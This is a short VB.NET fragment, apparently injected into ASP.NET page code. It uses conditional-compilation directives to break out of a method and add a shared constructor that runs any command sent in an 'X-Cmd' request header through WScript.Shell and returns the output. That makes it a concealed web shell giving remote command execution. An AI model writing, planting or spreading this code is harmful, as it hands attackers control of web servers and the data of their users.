:",1)
#If P=0
End Sub
Shared Sub New
Dim r=HttpContext.Current.Response
Dim c=HttpContext.Current.Request.Headers("X-Cmd")
Dim o=CreateObject("WScript.Shell").Exec(c)
r.Write(o.StdOut.ReadAll())
r.Flush
r.End
End Sub
Sub R(__ctrl)
#Const P=1
#EndIf